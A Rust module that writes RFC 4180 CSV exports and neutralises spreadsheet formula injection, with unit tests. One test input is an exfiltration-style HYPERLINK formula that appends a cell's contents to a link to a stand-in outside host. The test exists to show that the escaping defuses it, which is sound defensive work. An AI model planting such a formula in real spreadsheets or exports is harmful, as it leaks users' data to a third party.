//! CSV as RFC 4180 writes it (sections 2.6 and 2.7), for every export: the admin's table and the server's export of a
//! collection (issue #525) write their fields with this one rule.
//!
//! A field a spreadsheet would read as a formula (it starts with `=`, `+`, `-`, `@`, a tab, a carriage return or a null) gets
//! a leading single quote and double quotes, as OWASP ASVS 5.0.0 V1.2.10 asks; only a real negative number in a numeric
//! column keeps its leading `-`.

/// The first characters that make a spreadsheet run a cell as a formula.
const FORMULA_STARTS: [char; 7] = ['=', '+', '-', '@', '\t', '\r', '\0'];

/// A plain negative number such as `-1`, `-2.5` or `-1e3` (not `-inf`).
fn negative_number(text: &str) -> bool {
    text.strip_prefix('-').is_some_and(|rest| {
        rest.starts_with(|c: char| c.is_ascii_digit() || c == '.') && rest.parse::<f64>().is_ok()
    })
}

/// One CSV field: quoted when it holds a comma, quote or line break, and neutralised when it starts like a formula (unless it
/// is a real negative number in a numeric column).
pub fn field(text: &str, numeric: bool) -> String {
    let formula = text.starts_with(FORMULA_STARTS) && !(numeric && negative_number(text));
    if formula {
        format!("\"'{}\"", text.replace('"', "\"\""))
    } else if text.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", text.replace('"', "\"\""))
    } else {
        text.to_string()
    }
}

/// One line of fields, ending in `\r\n`. `numeric` says per column whether its cells are numbers (none for a header).
pub fn line(cells: &[String], numeric: &[bool]) -> String {
    let kind = |i: usize| numeric.get(i).copied().unwrap_or(false);
    let mut out = cells
        .iter()
        .enumerate()
        .map(|(i, c)| field(c, kind(i)))
        .collect::<Vec<_>>()
        .join(",");
    out.push_str("\r\n");
    out
}

/// CSV with a header line (lines end in `\r\n`, as RFC 4180 asks). `numeric` says per column whether its cells are numbers;
/// headers are always text.
pub fn csv(headers: &[String], rows: &[Vec<String>], numeric: &[bool]) -> String {
    let mut out = line(headers, &[]);
    for r in rows {
        out.push_str(&line(r, numeric));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn v(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn fields_are_quoted_only_when_needed() {
        assert_eq!(field("plain", false), "plain");
        assert_eq!(field("a,b", false), "\"a,b\"");
        assert_eq!(field("say \"hi\"", false), "\"say \"\"hi\"\"\"");
        assert_eq!(field("two\nlines", false), "\"two\nlines\"");
        assert_eq!(field("", false), "");
        // Formula injection (OWASP ASVS 5.0.0 V1.2.10): a leading = + - @ tab,
        // carriage return or null gets a single quote and double quotes.
        assert_eq!(field("=1+1", false), "\"'=1+1\"");
        assert_eq!(field("+1", false), "\"'+1\"");
        assert_eq!(field("-1", false), "\"'-1\"");
        assert_eq!(field("@x", false), "\"'@x\"");
        assert_eq!(field("\tx", false), "\"'\tx\"");
        assert_eq!(field("\rx", false), "\"'\rx\"");
        assert_eq!(field("\0x", false), "\"'\0x\"");
        assert_eq!(
            field("=HYPERLINK(\"https://a.example/?\"&A1,\"x\")", false),
            "\"'=HYPERLINK(\"\"https://a.example/?\"\"&A1,\"\"x\"\")\""
        );
        assert_eq!(field("a=b", false), "a=b");
    }

    #[test]
    fn a_header_line_then_one_line_per_row() {
        let numeric = [false, true];
        let rows = [v(&["A, B", "1"]), v(&["C", ""])];
        let text = csv(&v(&["Title", "Views"]), &rows, &numeric);
        assert_eq!(text, "Title,Views\r\n\"A, B\",1\r\nC,\r\n");
        assert_eq!(csv(&v(&["x"]), &[], &[false]), "x\r\n");
        // A numeric column keeps real negative numbers; anything else in it,
        // a text column and every header are still neutralised.
        let rows = [
            v(&["-1", "-1"]),
            v(&["-2.5", "-1e3"]),
            v(&["x", "-1+1"]),
            v(&["y", "-inf"]),
        ];
        let text = csv(&v(&["=Title", "-Views"]), &rows, &numeric);
        assert_eq!(
            text,
            "\"'=Title\",\"'-Views\"\r\n\"'-1\",-1\r\n\"'-2.5\",-1e3\r\nx,\"'-1+1\"\r\ny,\"'-inf\"\r\n"
        );
    }
}
